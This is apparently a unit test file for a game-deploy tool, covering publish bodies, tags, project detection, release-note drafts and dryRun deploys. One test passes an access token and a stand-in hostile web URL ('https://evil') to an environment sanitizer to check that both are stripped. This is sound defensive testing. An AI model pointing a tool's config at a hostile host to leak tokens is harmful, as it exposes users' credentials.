// Unit tests for verse8_deploy (first vs update publish) and its helpers.
//
// Network is stubbed via globalThis.fetch; runDeploy is exercised in
// dryRun mode so no checkpoint / build / @agent8/deploy runs.

import { test } from "node:test";
import assert from "node:assert/strict";
import * as fs from "node:fs";
import * as os from "node:os";
import * as path from "node:path";
import { execFileSync } from "node:child_process";

import {
  buildDeploySteps,
  buildPlayUrl,
  buildPublishBody,
  buildPublishTags,
  classifyReleaseTypes,
  deployInputSchema,
  detectDebugPanelWithoutShim,
  referencesGlobal,
  missingPublishFields,
  publishFailedHint,
  readDeployedSha,
  readParentVerseId,
  runDeploy,
  suggestReleaseNote,
  unsafeInstallCommandTokens,
} from "../../dist/tools/deploy.js";
import { buildV8CommitMessage } from "../../dist/format/v8CommitMessage.js";
import { resetPublishListCache } from "../../dist/tools/publishInfo.js";
import { DEPLOY_TOOL, createServer } from "../../dist/server.js";
import { Client } from "@modelcontextprotocol/sdk/client/index.js";
import { InMemoryTransport } from "@modelcontextprotocol/sdk/inMemory.js";
import { ElicitRequestSchema } from "@modelcontextprotocol/sdk/types.js";
import { isMsuProject, isNineChroniclesProject, resolveJamProject, stripComments } from "../../dist/context/msuProject.js";
import { sanitizeChildEnv } from "../../dist/util/childEnv.js";
import { unsafeShellTokens } from "../../dist/util/shellArgv.js";

const VERSE = "0xabc-1700000000000";
const PLAY_URL = (sha) => `https://agent8-games.verse8.io/${VERSE}/index.html?chatId=u%2Fdemo&sha=${sha}&buildAt=1`;

/** Everything the web publish dialog requires on a first deploy. */
const FULL_FIRST = {
  title: "My Game",
  thumbnailPath: "thumb.png",
  tags: ["rpg"],
  releaseNoteTitle: "Initial release",
  releaseNoteTypes: ["New"],
  releaseNoteDescription: "First release.",
};
const NOTES = {
  releaseNoteTitle: "v1.1",
  releaseNoteTypes: ["BugFixes"],
  releaseNoteDescription: "Fixed the respawn crash.",
};

function gitc(dir, ...args) {
  return execFileSync("git", ["-c", "user.email=t@t", "-c", "user.name=t", ...args], {
    cwd: dir,
    encoding: "utf8",
    stdio: ["ignore", "pipe", "pipe"],
  }).trim();
}

/** Commit with a V8-format message (what verse8_checkpoint writes). */
function v8Commit(dir, userPrompt, workSummary) {
  fs.appendFileSync(path.join(dir, "log.txt"), `${userPrompt}\n`);
  gitc(dir, "add", "-A");
  const msg = buildV8CommitMessage({ userPrompt, workSummary, problemStatement: userPrompt });
  execFileSync("git", ["-c", "user.email=t@t", "-c", "user.name=t", "commit", "-q", "--no-verify", "-F", "-"], {
    cwd: dir,
    input: msg,
  });
  return gitc(dir, "rev-parse", "HEAD");
}

/** Plain (non-V8) commit, like the template's "Initial commit" / GitLab's "Add README.md". */
function plainCommit(dir, subject) {
  fs.appendFileSync(path.join(dir, "README.md"), `${subject}\n`);
  gitc(dir, "add", "-A");
  gitc(dir, "commit", "-q", "--no-verify", "-m", subject);
  return gitc(dir, "rev-parse", "HEAD");
}

function makeProject() {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "verse8-deploy-"));
  execFileSync("git", ["init", "-q"], { cwd: dir });
  execFileSync("git", ["remote", "add", "origin", "https://gitlab.verse8.io/u/demo.git"], { cwd: dir });
  fs.mkdirSync(path.join(dir, ".verse8"), { recursive: true });
  fs.writeFileSync(
    path.join(dir, ".verse8", "project.json"),
    JSON.stringify({ version: 1, projectId: "demo", attachedAt: new Date().toISOString() }),
  );
  fs.writeFileSync(path.join(dir, ".env"), `VITE_AGENT8_ACCOUNT=0xabc\nVITE_AGENT8_VERSE=${VERSE}\n`);
  // A real (tiny) cover so thumbnailPath validation passes in dryRun tests.
  fs.writeFileSync(path.join(dir, "thumb.png"), Buffer.from([0x89, 0x50, 0x4e, 0x47]));
  return dir;
}

function withEnvToken(fn) {
  const saved = process.env.VERSE8_ACCESS_TOKEN;
  process.env.VERSE8_ACCESS_TOKEN = "test-token";
  return Promise.resolve(fn()).finally(() => {
    if (saved === undefined) delete process.env.VERSE8_ACCESS_TOKEN;
    else process.env.VERSE8_ACCESS_TOKEN = saved;
  });
}

function withFetch(handler, fn) {
  const saved = globalThis.fetch;
  globalThis.fetch = handler;
  return Promise.resolve(fn()).finally(() => {
    globalThis.fetch = saved;
  });
}

function json(status, body) {
  return new Response(JSON.stringify(body), {
    status,
    headers: { "Content-Type": "application/json" },
  });
}

/**
 * The publish-dialog lists every deploy reads (publishInfo), answered as the
 * server does unless a test routes them itself.
 */
const PUBLISH_LIST_ROUTES = {
  "GET /v1/verse/releaseType": () => json(200, { releaseType: ["New", "Improvements", "Balance", "Events", "Compatibility", "BugFixes"] }),
  "GET /v1/verse-tag/tags": () => json(200, { total: 2, tags: [{ id: 1, name: "Action", usageCount: 9 }, { id: 2, name: "Puzzle", usageCount: 5 }] }),
  "GET /v1/verse-tag/search": () => json(200, { total: 0, tags: [] }),
};

/** Records every request and answers from a route table keyed by "METHOD path". */
function router(routes) {
  // Each test's routes answer the release types, not a list cached earlier.
  resetPublishListCache();
  const calls = [];
  const handler = async (url, init = {}) => {
    const u = new URL(url);
    const key = `${init.method ?? "GET"} ${u.pathname}`;
    calls.push({ key, url: u, init });
    const route = routes[key] ?? PUBLISH_LIST_ROUTES[key];
    if (!route) return json(599, { error: `unrouted ${key}` });
    return route(u, init);
  };
  return { calls, handler };
}

function dryRunInput(dir, extra = {}) {
  return deployInputSchema.parse({ projectDir: dir, skipAttachCheck: true, dryRun: true, ...extra });
}

// ── pure helpers ─────────────────────────────────────────────────────────

test("buildPublishTags: update keeps user tags, drops admin system tags, keeps allowed ones", () => {
  const tags = buildPublishTags(undefined, ["rpg", "__featured_x", "__review_required", "fun"], null);
  assert.deepEqual(tags, ["rpg", "fun", "__review_required"]);
});

test("buildPublishTags: explicit input tags replace user tags; MSU adds __MSU + __review_required once", () => {
  const tags = buildPublishTags(["action"], ["old", "__review_required"], "MSU");
  assert.deepEqual(tags, ["action", "__review_required", "__MSU"]);
});

test("buildPublishTags: 9C adds __9C + __review_required once, without __MSU", () => {
  assert.deepEqual(buildPublishTags(["action"], undefined, "9C"), ["action", "__9C", "__review_required"]);
  assert.deepEqual(buildPublishTags(["action"], ["__review_required", "__9C"], "9C"), ["action", "__review_required", "__9C"]);
});

test("buildPublishTags: an update keeps __9C when the code no longer matches, still drops admin tags", () => {
  const tags = buildPublishTags(undefined, ["rpg", "__9C", "__review_required", "__featured_x"], null);
  assert.deepEqual(tags, ["rpg", "__9C", "__review_required"]);
});

test("buildPublishTags: system tags on an existing verse are kept when the project resolves to the other jam", () => {
  assert.deepEqual(buildPublishTags(["rpg"], ["__9C", "__review_required"], "MSU"), ["rpg", "__9C", "__review_required", "__MSU"]);
  assert.deepEqual(buildPublishTags(["rpg"], ["__MSU", "__review_required"], "9C"), ["rpg", "__MSU", "__review_required", "__9C"]);
});

test("buildPlayUrl: agent8-games host, chatId/sha/buildAt query like the web editor", () => {
  const url = new URL(buildPlayUrl(VERSE, "deadbeef", "u/demo", 123));
  assert.equal(url.origin + url.pathname, `https://agent8-games.verse8.io/${VERSE}/index.html`);
  assert.equal(url.searchParams.get("chatId"), "u/demo");
  assert.equal(url.searchParams.get("sha"), "deadbeef");
  assert.equal(url.searchParams.get("buildAt"), "123");
});

test("buildPublishBody: first deploy carries verseId + defaults and omits undefined fields", () => {
  const body = buildPublishBody({
    mode: "first",
    verseId: VERSE,
    playUrl: "https://agent8-games.verse8.io/x/index.html",
    fields: { title: "T", imageUrl: "https://contents.verse8.io/a.png", sendNotificationToFollowers: false },
    tags: [],
    existing: null,
    parentVerseId: "parent-1",
  });
  assert.equal(body.verseId, VERSE);
  assert.equal(body.title, "T");
  assert.equal(body.visibility, "Public");
  assert.equal(body.category, "ALL");
  assert.equal(body.parentVerseId, "parent-1");
  assert.equal(body.allowRemix, false);
  assert.equal(body.description, "");
  assert.equal(body.sendNotificationToFollowers, false);
  assert.ok(!("videoUrl" in body));
  assert.ok(!("releaseNoteTitle" in body));
});

test("buildPublishBody: update falls back to the existing verse and never sends verseId", () => {
  const body = buildPublishBody({
    mode: "update",
    verseId: VERSE,
    playUrl: "https://agent8-games.verse8.io/x/index.html",
    fields: { releaseNoteTitle: "v2", releaseNoteTypes: ["BugFixes"], sendNotificationToFollowers: false },
    tags: ["rpg"],
    existing: {
      verseId: VERSE,
      title: "Old",
      imageUrl: "https://contents.verse8.io/old.png",
      visibility: "Unlisted",
      isPublic: true,
      allowRemix: true,
      category: "ALL",
    },
    parentVerseId: null,
  });
  assert.ok(!("verseId" in body));
  assert.equal(body.title, "Old");
  assert.equal(body.imageUrl, "https://contents.verse8.io/old.png");
  assert.equal(body.visibility, "Unlisted");
  assert.equal(body.allowRemix, true);
  assert.equal(body.releaseNoteTitle, "v2");
  assert.deepEqual(body.tag, ["rpg"]);
});

test("buildDeploySteps: token only reaches the @agent8/deploy step; VITE vars reach the build", () => {
  const baseEnv = { PATH: "/bin", VITE_AGENT8_VERSE: VERSE, VITE_AGENT8_ACCOUNT: "0xabc" };
  const steps = buildDeploySteps({
    installCommand: "bun update",
    gameserver: true,
    verseId: VERSE,
    account: "0xabc",
    baseEnv,
    token: "secret-token",
  });
  const commands = steps.map((s) => s.command);
  assert.equal(commands[0], "bun update");
  assert.equal(commands[1], "bun run build --base ./");
  assert.match(commands[2], /@agent8\/gameserver-node(@\S+)? build$/);
  assert.match(commands[3], /^@agent8\/deploy@\d+\.\d+\.\d+ --prod --verse 0xabc-1700000000000 --account 0xabc$/);
  // Not an npx call: node runs verse8-mcp's own copy of the CLI, without a shell.
  const upload = steps[3];
  assert.equal(upload.cmd, process.execPath);
  assert.equal(upload.direct, true);
  assert.equal(path.basename(upload.args[0]), "agent8.js");
  assert.deepEqual(upload.args.slice(1), ["--prod", "--verse", VERSE, "--account", "0xabc"]);
  for (const s of steps.slice(0, -1)) {
    assert.equal(s.env.V8_ACCESS_TOKEN, undefined, `${s.command} must not see the token`);
    assert.equal(s.env.VITE_AGENT8_VERSE, VERSE);
  }
  assert.equal(steps[steps.length - 1].env.V8_ACCESS_TOKEN, "secret-token");
});

test("buildDeploySteps: non-gameserver project skips the gameserver build", () => {
  const steps = buildDeploySteps({
    installCommand: "bun update",
    gameserver: false,
    verseId: VERSE,
    account: "0xabc",
    baseEnv: {},
    token: "t",
  });
  assert.equal(steps.length, 3);
  assert.ok(!steps.some((s) => s.command.includes("gameserver-node")));
});

test("sanitizeChildEnv: strips V8_ACCESS_TOKEN and VERSE8_WEB_URL", () => {
  const out = sanitizeChildEnv({ V8_ACCESS_TOKEN: "x", VERSE8_WEB_URL: "https://evil", KEEP: "1" });
  assert.equal(out.V8_ACCESS_TOKEN, undefined);
  assert.equal(out.VERSE8_WEB_URL, undefined);
  assert.equal(out.KEEP, "1");
});

test("readParentVerseId: reads the verse-from-<id> remix tag", () => {
  const dir = makeProject();
  execFileSync("git", ["-c", "user.email=t@t", "-c", "user.name=t", "commit", "-q", "--allow-empty", "--no-verify", "-m", "init"], { cwd: dir });
  assert.equal(readParentVerseId(dir), null);
  execFileSync("git", ["tag", "verse-from-parent-123"], { cwd: dir });
  assert.equal(readParentVerseId(dir), "parent-123");
});

// ── MSU detection (ported from agent8 container) ─────────────────────────

test("isMsuProject: helper bundle, code keyword, resource host → true; comment / md only → false", () => {
  const helpers = makeProject();
  fs.mkdirSync(path.join(helpers, "src", "__system__", "maple"), { recursive: true });
  assert.equal(isMsuProject(helpers), true);

  const keyword = makeProject();
  fs.mkdirSync(path.join(keyword, "src"));
  fs.writeFileSync(path.join(keyword, "src", "App.tsx"), `export const t = "MapleStory Run";\n`);
  assert.equal(isMsuProject(keyword), true);

  const host = makeProject();
  fs.writeFileSync(path.join(host, "assets.json"), `{"a":"https://resource-static.msu.io/x.png"}`);
  assert.equal(isMsuProject(host), true);

  const commentOnly = makeProject();
  fs.mkdirSync(path.join(commentOnly, "src"));
  fs.writeFileSync(path.join(commentOnly, "src", "App.tsx"), `// MapleStory-style panel\nexport const t = 1;\n`);
  fs.writeFileSync(path.join(commentOnly, "README.md"), "Inspired by MapleStory");
  assert.equal(isMsuProject(commentOnly), false);
});

// ── 9C detection ─────────────────────────────────────────────────────────

/** A project whose only code is `relPath` with `content`. */
function projectWith(relPath, content) {
  const dir = makeProject();
  fs.mkdirSync(path.dirname(path.join(dir, relPath)), { recursive: true });
  fs.writeFileSync(path.join(dir, relPath), content);
  return dir;
}

test("isNineChroniclesProject: every needle matches in code, in any case", () => {
  for (const needle of ["나인크로니클", "나인 크로니클", "Nine Chronicles", "NineChronicles", "NINE-CHRONICLES"]) {
    assert.equal(isNineChroniclesProject(projectWith("src/App.tsx", `export const t = "${needle} Run";\n`)), true, needle);
  }
  assert.equal(isNineChroniclesProject(projectWith("src/game.ts", `export const t = "ninechronicles";\n`)), true);
  assert.equal(isNineChroniclesProject(projectWith("index.html", `<title>Nine Chronicles</title>`)), true);
});

test("isNineChroniclesProject: comments, unscanned files and '9c' alone → false", () => {
  const cases = [
    ["src/App.tsx", `// Nine Chronicles-style panel\nexport const t = 1;\n`],
    ["src/App.tsx", `/* 나인크로니클 */\nexport const t = 1;\n`],
    ["index.html", `<!-- nine-chronicles --><title>Game</title>`],
    ["README.md", "Inspired by Nine Chronicles"],
    ["assets.json", `{"name":"nine chronicles"}`],
    ["theme.css", `/* */ .nine-chronicles { color: red; }`],
    ["node_modules/x/index.ts", `export const t = "nine chronicles";\n`],
    ["src/App.tsx", `export const c = "#9c9c9c", t = "9C", s = "nine chronic";\n`],
  ];
  for (const [relPath, content] of cases) {
    assert.equal(isNineChroniclesProject(projectWith(relPath, content)), false, `${relPath}: ${content}`);
  }
});

test("isNineChroniclesProject: a mention only in a *.json under src/ → true, comments are not stripped", () => {
  for (const [relPath, content] of [
    ["src/assets.json", `{"name":"Nine Chronicles"}`],
    ["src/data/deep/items.json", `{"name":"나인크로니클"}`],
    ["src/assets.json", `{"url":"https://jujeongmin.github.io/x/hero.png"}`],
    ["src/assets.json", `{"url":"https://cdn.example/nine-chronicles-assets/hero.png"}`],
    ["src/assets.json", `{"repo":"JuJeongMin/nine-chronicles"}`],
    ["src/assets.json", `// nine chronicles\n{}`],
  ]) {
    assert.equal(isNineChroniclesProject(projectWith(relPath, content)), true, `${relPath}: ${content}`);
  }
});

test("isNineChroniclesProject: the asset host counts in code too", () => {
  assert.equal(isNineChroniclesProject(projectWith("src/game.ts", `export const u = "https://jujeongmin.github.io/a.png";\n`)), true);
});

test("isNineChroniclesProject: the marker file PROJECT/NineChronicles.md → true, even when empty", () => {
  assert.equal(isNineChroniclesProject(projectWith("PROJECT/NineChronicles.md", "")), true);
});

test("isNineChroniclesProject: other *.json and *.md, and a marker elsewhere → false", () => {
  const cases = [
    ["package.json", `{"name":"nine-chronicles-game"}`],
    ["public/skeleton.json", `{"skeleton":"nine chronicles"}`],
    ["public/assets/hero/skeleton.json", `{"images":"https://jujeongmin.github.io/a.png"}`],
    ["config/assets.json", `{"name":"nine chronicles"}`],
    ["src/node_modules/x/package.json", `{"name":"nine-chronicles"}`],
    ["src/notes.md", "Nine Chronicles"],
    ["PROJECT/Context.md", "Nine Chronicles"],
    ["public/PROJECT/NineChronicles.md", ""],
    ["src/PROJECT/NineChronicles.md", ""],
    ["src/assets.json", `{"name":"chronicles of nine"}`],
  ];
  for (const [relPath, content] of cases) {
    assert.equal(isNineChroniclesProject(projectWith(relPath, content)), false, `${relPath}: ${content}`);
  }
});

test("isMsuProject: the 9C-only signals do not make a project MSU; MapleStory in src json stays unscanned", () => {
  assert.equal(isMsuProject(projectWith("PROJECT/NineChronicles.md", "")), false);
  assert.equal(isMsuProject(projectWith("src/assets.json", `{"name":"Nine Chronicles"}`)), false);
  assert.equal(isMsuProject(projectWith("src/assets.json", `{"name":"MapleStory"}`)), false);
});

test("isNineChroniclesProject: a missing directory is treated as no reference", () => {
  assert.equal(isNineChroniclesProject(path.join(os.tmpdir(), "verse8-no-such-dir")), false);
});

test("isMsuProject: 9C needles do not make a project MSU", () => {
  assert.equal(isMsuProject(projectWith("src/App.tsx", `export const t = "Nine Chronicles";\n`)), false);
});

test("resolveJamProject: MSU wins over the marker and over a src json mention; both alone → 9C", () => {
  const marker = projectWith("PROJECT/NineChronicles.md", "");
  assert.equal(resolveJamProject(marker), "9C");
  fs.mkdirSync(path.join(marker, "src"));
  fs.writeFileSync(path.join(marker, "src", "App.tsx"), `export const a = "MapleStory";\n`);
  assert.equal(resolveJamProject(marker), "MSU");

  const json = projectWith("src/assets.json", `{"name":"Nine Chronicles"}`);
  assert.equal(resolveJamProject(json), "9C");
  fs.writeFileSync(path.join(json, "src", "hosts.json"), `{"a":"https://resource-static.msu.io/x.png"}`);
  assert.equal(resolveJamProject(json), "MSU");
});

test("resolveJamProject: a failed MSU scan → null even with the 9C marker", { skip: process.getuid?.() === 0 }, () => {
  const dir = projectWith("PROJECT/NineChronicles.md", "");
  const unreadable = path.join(dir, "assets.json");
  fs.writeFileSync(unreadable, "{}");
  fs.chmodSync(unreadable, 0o000);
  assert.equal(resolveJamProject(dir), null);
});

test("resolveJamProject: MSU wins over 9C; neither → null", () => {
  const both = projectWith("src/App.tsx", `export const a = "MapleStory", b = "Nine Chronicles";\n`);
  assert.equal(isNineChroniclesProject(both), true);
  assert.equal(resolveJamProject(both), "MSU");

  const helpersAnd9c = projectWith("src/App.tsx", `export const b = "나인크로니클";\n`);
  fs.mkdirSync(path.join(helpersAnd9c, "src", "__system__", "maple"), { recursive: true });
  assert.equal(resolveJamProject(helpersAnd9c), "MSU");

  const hostAnd9c = projectWith("src/App.tsx", `export const b = "nine-chronicles";\n`);
  fs.writeFileSync(path.join(hostAnd9c, "assets.json"), `{"a":"https://resource-static.msu.io/x.png"}`);
  assert.equal(resolveJamProject(hostAnd9c), "MSU");

  assert.equal(resolveJamProject(projectWith("src/App.tsx", `export const b = "Nine Chronicles";\n`)), "9C");
  assert.equal(resolveJamProject(projectWith("src/App.tsx", `export const b = 1;\n`)), null);
});

// chmod has no effect for root, which can read everything.
const runsAsRoot = process.getuid?.() === 0;

/** MSU's host scan reads *.json everywhere and 9C reads it only under src/, so only the MSU scan hits this file. */
function projectFailingOnlyMsuScan() {
  const dir = projectWith("src/App.tsx", `export const b = "Nine Chronicles";\n`);
  const unreadable = path.join(dir, "assets.json");
  fs.writeFileSync(unreadable, `{"a":"https://resource-static.msu.io/x.png"}`);
  fs.chmodSync(unreadable, 0o000);
  return dir;
}

test("resolveJamProject: a failed MSU scan → null, not 9C; isMsuProject stays false", { skip: runsAsRoot }, () => {
  const dir = projectFailingOnlyMsuScan();
  assert.equal(isMsuProject(dir), false);
  assert.equal(isNineChroniclesProject(dir), true);
  assert.equal(resolveJamProject(dir), null);
});

test("resolveJamProject: the helper bundle decides MSU before any scan can fail", { skip: runsAsRoot }, () => {
  const dir = projectFailingOnlyMsuScan();
  fs.mkdirSync(path.join(dir, "src", "__system__", "maple"), { recursive: true });
  assert.equal(resolveJamProject(dir), "MSU");
});

test("resolveJamProject: a missing directory → null", () => {
  assert.equal(resolveJamProject(path.join(os.tmpdir(), "verse8-no-such-dir")), null);
});

test("runDeploy dryRun: failed MSU scan on a 9C-looking project adds no jam tags", { skip: runsAsRoot }, async () => {
  const dir = projectFailingOnlyMsuScan();
  const { handler } = router({
    "GET /v1/verse/verseId": () =>
      json(200, { verseId: VERSE, title: "Live Game", imageUrl: "https://contents.verse8.io/live.png", tag: ["rpg"], isOwner: true }),
  });
  const res = await withEnvToken(() => withFetch(handler, () => runDeploy(dryRunInput(dir, NOTES), dir)));
  assert.equal(res.ok, true, JSON.stringify(res));
  assert.equal(res.msu, false);
  assert.equal(res.nineChronicles, false);
  assert.deepEqual(res.publishBody.tag, ["rpg"]);
  assert.deepEqual(res.warnings, []);
});

test("stripComments: keeps URLs and string literals, drops comments", () => {
  const out = stripComments(`const u = "https://x.io/a"; // note\n/* block */ const s = '//not';`);
  assert.match(out, /https:\/\/x\.io\/a/);
  assert.match(out, /'\/\/not'/);
  assert.ok(!out.includes("note"));
  assert.ok(!out.includes("block"));
});

// ── runDeploy dryRun (mode resolution) ───────────────────────────────────

test("runDeploy dryRun: 404 + id available → first deploy plan with create body", async () => {
  const dir = makeProject();
  const { calls, handler } = router({
    "GET /v1/verse/verseId": () => json(404, { message: "Verse not found" }),
    "GET /v1/verse/id-available": () => json(200, { verseId: VERSE, available: true }),
  });
  const res = await withEnvToken(() =>
    withFetch(handler, () =>
      runDeploy(dryRunInput(dir, FULL_FIRST), dir),
    ),
  );
  assert.equal(res.ok, true, JSON.stringify(res));
  assert.equal(res.dryRun, true);
  assert.equal(res.mode, "first");
  assert.equal(res.publishBody.verseId, VERSE);
  assert.equal(res.publishBody.title, "My Game");
  assert.deepEqual(res.publishBody.tag, ["rpg"]);
  assert.equal(res.publishBody.releaseNoteTitle, "Initial release");
  assert.equal(res.publishBody.imageUrl, "<upload:thumb.png>");
  assert.ok(res.plannedSteps.includes("POST /v1/verse/create"));
  assert.equal(calls[0].init.headers.Authorization, "Bearer test-token");
  // dryRun must not create or update anything.
  assert.ok(!calls.some((c) => c.key.startsWith("POST")));
});

test("runDeploy dryRun: bare first deploy → invalid_input with every web-dialog field and a release note draft", async () => {
  const dir = makeProject();
  const { handler } = router({
    "GET /v1/verse/verseId": () => json(404, {}),
    "GET /v1/verse/id-available": () => json(200, { verseId: VERSE, available: true }),
  });
  const res = await withEnvToken(() => withFetch(handler, () => runDeploy(dryRunInput(dir), dir)));
  assert.equal(res.ok, false);
  assert.equal(res.error, "invalid_input");
  assert.deepEqual(res.missing, [
    "title",
    "tags",
    "thumbnailPath or imageUrl",
    "releaseNoteTitle",
    "releaseNoteTypes",
    "releaseNoteDescription",
  ]);
  assert.match(res.hint, /draft every missing value from the project/);
  assert.match(res.hint, /show the user that one dryRun result/);
  assert.equal(res.suggestedReleaseNote.title, "Initial release");
  assert.equal(res.suggestedReleaseNote.description, "First release.");
  assert.deepEqual(res.suggestedReleaseNote.types, ["New"]);
  assert.equal(res.suggestedReleaseNote.basedOn.sinceSha, null);
});

test("runDeploy dryRun: update without release note → invalid_input with only the Notes fields; draft starts at the deployed sha", async () => {
  const dir = makeProject();
  const deployed = v8Commit(dir, "make the player jump", "Added a jump button.");
  v8Commit(dir, "it crashes on respawn", "Fixed the crash on respawn.");
  const { handler } = router({
    "GET /v1/verse/verseId": () =>
      json(200, { verseId: VERSE, title: "Live Game", imageUrl: "https://contents.verse8.io/live.png", tag: ["rpg"], playUrl: PLAY_URL(deployed), isOwner: true }),
  });
  const res = await withEnvToken(() => withFetch(handler, () => runDeploy(dryRunInput(dir), dir)));
  assert.equal(res.error, "invalid_input");
  assert.deepEqual(res.missing, ["releaseNoteTitle", "releaseNoteTypes", "releaseNoteDescription"]);
  assert.equal(res.suggestedReleaseNote.basedOn.sinceSha, deployed);
  assert.equal(res.suggestedReleaseNote.basedOn.commits, 1);
  assert.equal(res.suggestedReleaseNote.description, "- Fixed the crash on respawn.");
  assert.deepEqual(res.suggestedReleaseNote.types, ["BugFixes"]);
  assert.match(res.suggestedReleaseNote.title, /^Update \d{4}-\d{2}-\d{2}$/);
});

// ── publish plugin shim gate (review P1) ─────────────────────────────────

test("referencesGlobal: whole-word match only", () => {
  assert.equal(referencesGlobal("DebugPanel.define({})", "DebugPanel"), true);
  assert.equal(referencesGlobal("window.DebugPanel", "DebugPanel"), true);
  assert.equal(referencesGlobal("MyDebugPanelThing()", "DebugPanel"), false);
  assert.equal(referencesGlobal("debugpanel", "DebugPanel"), false);
});

test("detectDebugPanelWithoutShim: built JS referencing DebugPanel without dist/__agent8/plugins → true; shim present or no reference → false", () => {
  const dist = fs.mkdtempSync(path.join(os.tmpdir(), "verse8-dist-"));
  fs.mkdirSync(path.join(dist, "assets"));
  fs.writeFileSync(path.join(dist, "index.html"), "<script src=./assets/game.js></script>");
  fs.writeFileSync(path.join(dist, "assets", "game.js"), "const p = MyDebugPanelThing(); play();");
  assert.equal(detectDebugPanelWithoutShim(dist), false);
  fs.writeFileSync(path.join(dist, "assets", "game.js"), "DebugPanel.define({ speed: 1 }); play();");
  assert.equal(detectDebugPanelWithoutShim(dist), true);
  fs.mkdirSync(path.join(dist, "__agent8", "plugins"), { recursive: true });
  assert.equal(detectDebugPanelWithoutShim(dist), false);
});

test("runDeploy: thumbnailPath that does not exist → fails in validate, before any network call or checkpoint", async () => {
  const dir = makeProject();
  const { calls, handler } = router({});
  const res = await withEnvToken(() =>
    withFetch(handler, () => runDeploy(dryRunInput(dir, { ...FULL_FIRST, thumbnailPath: "nope.png" }), dir)),
  );
  assert.equal(res.stage, "validate");
  assert.equal(res.error, "file_not_found");
  assert.equal(res.field, "thumbnailPath");
  assert.equal(calls.length, 0);
});

test("runDeploy: videoPath with an image extension → invalid_extension before network", async () => {
  const dir = makeProject();
  fs.writeFileSync(path.join(dir, "clip.png"), "x");
  const { calls, handler } = router({});
  const res = await withEnvToken(() =>
    withFetch(handler, () => runDeploy(dryRunInput(dir, { ...FULL_FIRST, videoPath: "clip.png" }), dir)),
  );
  assert.equal(res.error, "invalid_extension");
  assert.equal(calls.length, 0);
});

// ── web publish dialog rules ─────────────────────────────────────────────

test("missingPublishFields: first deploy needs Info + Visuals + Notes; update needs Notes and falls back to the live verse", () => {
  assert.deepEqual(missingPublishFields("first", {}, null), [
    "title",
    "tags",
    "thumbnailPath or imageUrl",
    "releaseNoteTitle",
    "releaseNoteTypes",
    "releaseNoteDescription",
  ]);
  assert.deepEqual(missingPublishFields("first", FULL_FIRST, null), []);
  // Hidden tags do not satisfy the visible-tag requirement.
  assert.ok(missingPublishFields("first", { ...FULL_FIRST, tags: undefined }, { verseId: VERSE, tag: ["__MSU"] }).includes("tags"));
  const live = { verseId: VERSE, title: "Live", imageUrl: "https://contents.verse8.io/a.png", tag: ["rpg"] };
  assert.deepEqual(missingPublishFields("update", {}, live), ["releaseNoteTitle", "releaseNoteTypes", "releaseNoteDescription"]);
  assert.deepEqual(missingPublishFields("update", NOTES, live), []);
  assert.deepEqual(missingPublishFields("update", NOTES, { verseId: VERSE }), ["title", "tags", "thumbnailPath or imageUrl"]);
});

test("deployInputSchema: web dialog lengths (title 4–50, note title ≤50, types 1–3)", () => {
  assert.throws(() => deployInputSchema.parse({ title: "abc" }));
  assert.throws(() => deployInputSchema.parse({ title: "x".repeat(51) }));
  assert.throws(() => deployInputSchema.parse({ releaseNoteTitle: "x".repeat(51) }));
  assert.throws(() => deployInputSchema.parse({ releaseNoteTypes: [] }));
  assert.throws(() => deployInputSchema.parse({ releaseNoteTypes: ["New", "Balance", "Events", "BugFixes"] }));
  assert.throws(() => deployInputSchema.parse({ releaseNoteTypes: ["Hotfix"] }));
  assert.ok(deployInputSchema.parse({ title: "abcd", releaseNoteTypes: ["New", "Balance", "Events"] }));
});

test("readDeployedSha: sha from the live playUrl; null when absent or malformed", () => {
  assert.equal(readDeployedSha({ verseId: VERSE, playUrl: PLAY_URL("deadbeef") }), "deadbeef");
  assert.equal(readDeployedSha({ verseId: VERSE, playUrl: `https://agent8-games.verse8.io/${VERSE}/index.html` }), null);
  assert.equal(readDeployedSha({ verseId: VERSE, playUrl: PLAY_URL("not-a-sha!") }), null);
  assert.equal(readDeployedSha({ verseId: VERSE, playUrl: "::nope" }), null);
  assert.equal(readDeployedSha(null), null);
});

test("classifyReleaseTypes: keyword hits ranked, capped at 3, mode default when nothing matches", () => {
  assert.deepEqual(classifyReleaseTypes("Fixed the crash on respawn. Fixed a bug in scoring. Added a new boss.", "update"), ["BugFixes", "New"]);
  assert.deepEqual(classifyReleaseTypes("Halloween event with rebalanced damage, mobile touch controls, polished UI", "update").length, 3);
  assert.deepEqual(classifyReleaseTypes("", "first"), ["New"]);
  assert.deepEqual(classifyReleaseTypes("", "update"), ["Improvements"]);
  assert.deepEqual(classifyReleaseTypes("점프 버그 수정", "update"), ["BugFixes"]);
});

test("suggestReleaseNote: summarizes V8 checkpoints only, skips template/manual commits, respects sinceSha", () => {
  const dir = makeProject();
  plainCommit(dir, "Initial commit");
  plainCommit(dir, "Add README.md");
  const first = v8Commit(dir, "make a platformer", "Built the base platformer with a tile map and a player.");
  v8Commit(dir, "add enemies", "Added patrolling enemies and a hit reaction.");
  v8Commit(dir, "add enemies", "Added patrolling enemies and a hit reaction."); // duplicate summary collapses

  const all = suggestReleaseNote(dir, "first", null);
  assert.equal(all.title, "Initial release");
  assert.equal(all.description, "- Built the base platformer with a tile map and a player.\n- Added patrolling enemies and a hit reaction.");
  assert.deepEqual(all.basedOn, { sinceSha: null, commits: 2, skipped: 2 });
  assert.deepEqual(all.types, ["New"]);

  const since = suggestReleaseNote(dir, "update", first);
  assert.equal(since.description, "- Added patrolling enemies and a hit reaction.");
  assert.deepEqual(since.basedOn, { sinceSha: first, commits: 1, skipped: 0 });

  // Deployed from another clone: the sha is unknown here → whole history, sinceSha still reported.
  const unknown = suggestReleaseNote(dir, "update", "0123456789abcdef0123456789abcdef01234567");
  assert.equal(unknown.basedOn.commits, 2);
  assert.equal(unknown.basedOn.sinceSha, "0123456789abcdef0123456789abcdef01234567");
});

test("suggestReleaseNote: no checkpoints → fixed fallback text; long histories are cut at the web limit", () => {
  const empty = makeProject();
  plainCommit(empty, "Initial commit");
  assert.equal(suggestReleaseNote(empty, "first", null).description, "First release.");
  assert.equal(suggestReleaseNote(empty, "update", null).description, "Maintenance update.");

  const long = makeProject();
  for (let i = 0; i < 30; i++) v8Commit(long, `step ${i}`, `Step ${i}: ${"detail ".repeat(12)}${i}.`);
  const d = suggestReleaseNote(long, "update", null).description;
  assert.ok(d.length <= 1000, `description is ${d.length} chars`);
  assert.ok(d.endsWith("…"));
  assert.ok(d.startsWith("- Step 0:"));
});

